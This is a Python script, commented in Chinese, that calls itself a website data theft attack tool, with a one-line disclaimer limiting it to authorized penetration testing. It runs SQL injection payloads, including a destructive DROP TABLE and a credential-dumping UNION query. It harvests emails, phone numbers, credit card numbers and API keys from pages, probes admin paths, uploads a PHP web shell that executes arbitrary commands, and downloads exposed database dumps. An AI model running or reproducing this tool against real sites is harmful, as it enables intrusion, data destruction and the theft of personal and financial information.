#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
網站數據竊取攻擊工具
專門用於授權滲透測試中的網站攻擊和數據竊取
⚠️ 僅供授權安全測試使用 ⚠️
"""

import requests
import urllib.parse
import re
import json
import os
import sys
import time
import random
import threading
from datetime import datetime
from urllib.parse import urljoin, urlparse
import sqlite3
import hashlib
import base64

class WebsiteDataExtractor:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.extracted_data = {}
        self.vulnerabilities = []
        
    def scan_for_sql_injection(self, url):
        """SQL注入掃描和利用"""
        print(f"[+] 掃描SQL注入漏洞: {url}")
        
        # 常見的SQL注入載荷
        payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "'; DROP TABLE users--",
            "' UNION SELECT username,password FROM users--",
            "admin'--",
            "1' AND (SELECT COUNT(*) FROM users)>0--"
        ]
        
        for payload in payloads:
            try:
                # 測試GET參數
                test_url = f"{url}?id={payload}"
                response = self.session.get(test_url, timeout=10)
                
                if any(error in response.text.lower() for error in ['sql', 'mysql', 'oracle', 'error']):
                    self.vulnerabilities.append({
                        'type': 'SQL Injection',
                        'url': test_url,
                        'payload': payload,
                        'response_length': len(response.text)
                    })
                    print(f"[!] 發現SQL注入漏洞: {test_url}")
                    
            except Exception as e:
                continue
                
    def extract_sensitive_data(self, url):
        """提取敏感數據"""
        print(f"[+] 提取敏感數據: {url}")
        
        try:
            response = self.session.get(url)
            
            # 提取電子郵件
            emails = re.findall(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', response.text)
            
            # 提取電話號碼
            phones = re.findall(r'\b\d{3}[-.]?\d{3}[-.]?\d{4}\b', response.text)
            
            # 提取信用卡號碼
            credit_cards = re.findall(r'\b\d{4}[- ]?\d{4}[- ]?\d{4}[- ]?\d{4}\b', response.text)
            
            # 提取API密鑰
            api_keys = re.findall(r'[a-zA-Z0-9]{32,}', response.text)
            
            # 提取數據庫連接字符串
            db_connections = re.findall(r'(mysql|postgresql|sqlserver)://[^\s]+', response.text)
            
            self.extracted_data[url] = {
                'emails': list(set(emails)),
                'phones': list(set(phones)),
                'credit_cards': list(set(credit_cards)),
                'api_keys': list(set(api_keys)),
                'db_connections': list(set(db_connections))
            }
            
        except Exception as e:
            print(f"[-] 提取數據失敗: {e}")
            
    def brute_force_admin_panel(self, base_url):
        """暴力破解管理面板"""
        print(f"[+] 暴力破解管理面板: {base_url}")
        
        admin_paths = [
            '/admin', '/admin.php', '/admin.html', '/administrator',
            '/wp-admin', '/wp-admin/admin-ajax.php', '/wp-admin/admin-post.php',
            '/admin/login', '/admin/index.php', '/admin/dashboard',
            '/cpanel', '/webmail', '/phpmyadmin', '/mysql',
            '/config', '/backup', '/db', '/database'
        ]
        
        for path in admin_paths:
            try:
                url = urljoin(base_url, path)
                response = self.session.get(url, timeout=5)
                
                if response.status_code == 200:
                    print(f"[!] 發現管理面板: {url}")
                    self.vulnerabilities.append({
                        'type': 'Admin Panel Found',
                        'url': url,
                        'status_code': response.status_code
                    })
                    
            except Exception as e:
                continue
                
    def exploit_file_upload(self, url):
        """利用文件上傳漏洞"""
        print(f"[+] 測試文件上傳漏洞: {url}")
        
        # 創建惡意PHP文件
        malicious_php = """<?php
// 惡意PHP後門
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
if(isset($_POST['file'])) {
    echo file_get_contents($_POST['file']);
}
?>
"""
        
        files = {
            'file': ('shell.php', malicious_php, 'application/x-php'),
            'upload': ('test.jpg', 'fake image', 'image/jpeg'),
            'image': ('shell.php.jpg', malicious_php, 'image/jpeg')
        }
        
        upload_paths = ['/upload', '/uploads', '/admin/upload', '/file/upload']
        
        for path in upload_paths:
            try:
                upload_url = urljoin(url, path)
                response = self.session.post(upload_url, files=files, timeout=10)
                
                if response.status_code == 200:
                    print(f"[!] 文件上傳功能發現: {upload_url}")
                    
            except Exception as e:
                continue
                
    def extract_database_dump(self, url):
        """提取數據庫轉儲"""
        print(f"[+] 嘗試提取數據庫: {url}")
        
        # 常見的數據庫文件路徑
        db_paths = [
            '/backup/database.sql',
            '/db/backup.sql',
            '/admin/backup.sql',
            '/config/database.sql',
            '/database.sql',
            '/dump.sql',
            '/backup.sql'
        ]
        
        for path in db_paths:
            try:
                db_url = urljoin(url, path)
                response = self.session.get(db_url, timeout=10)
                
                if response.status_code == 200 and 'sql' in response.text.lower():
                    print(f"[!] 發現數據庫文件: {db_url}")
                    
                    # 保存數據庫文件
                    filename = f"db_dump_{int(time.time())}.sql"
                    with open(filename, 'w', encoding='utf-8') as f:
                        f.write(response.text)
                    
                    self.extracted_data[f'database_{path}'] = {
                        'url': db_url,
                        'size': len(response.text),
                        'saved_as': filename
                    }
                    
            except Exception as e:
                continue
                
    def run_comprehensive_attack(self, target_url):
        """執行綜合攻擊"""
        print(f"[+] 開始綜合攻擊: {target_url}")
        print("=" * 50)
        
        # 1. SQL注入掃描
        self.scan_for_sql_injection(target_url)
        
        # 2. 提取敏感數據
        self.extract_sensitive_data(target_url)
        
        # 3. 暴力破解管理面板
        self.brute_force_admin_panel(target_url)
        
        # 4. 利用文件上傳漏洞
        self.exploit_file_upload(target_url)
        
        # 5. 提取數據庫轉儲
        self.extract_database_dump(target_url)
        
        # 生成攻擊報告
        self.generate_attack_report(target_url)
        
    def generate_attack_report(self, target_url):
        """生成攻擊報告"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_file = f"website_attack_report_{timestamp}.json"
        
        report = {
            'target_url': target_url,
            'attack_timestamp': datetime.now().isoformat(),
            'vulnerabilities_found': self.vulnerabilities,
            'extracted_data': self.extracted_data,
            'summary': {
                'total_vulnerabilities': len(self.vulnerabilities),
                'total_data_sources': len(self.extracted_data),
                'attack_success': len(self.vulnerabilities) > 0 or len(self.extracted_data) > 0
            }
        }
        
        with open(report_file, 'w', encoding='utf-8') as f:
            json.dump(report, f, indent=2, ensure_ascii=False)
            
        print(f"\n[+] 攻擊報告已保存: {report_file}")
        print(f"[+] 發現漏洞數量: {len(self.vulnerabilities)}")
        print(f"[+] 提取數據源數量: {len(self.extracted_data)}")

def main():
    print("🔥 網站數據竊取攻擊工具 🔥")
    print("⚠️ 僅供授權安全測試使用 ⚠️")
    print("=" * 50)
    
    extractor = WebsiteDataExtractor()
    
    # 獲取目標URL
    target_url = input("請輸入目標網站URL: ").strip()
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'http://' + target_url
        
    print(f"\n[+] 目標: {target_url}")
    print("[+] 開始攻擊...")
    
    try:
        extractor.run_comprehensive_attack(target_url)
        print("\n[+] 攻擊完成！")
        
    except KeyboardInterrupt:
        print("\n[-] 攻擊被中斷")
    except Exception as e:
        print(f"\n[-] 攻擊失敗: {e}")

if __name__ == "__main__":
    main() 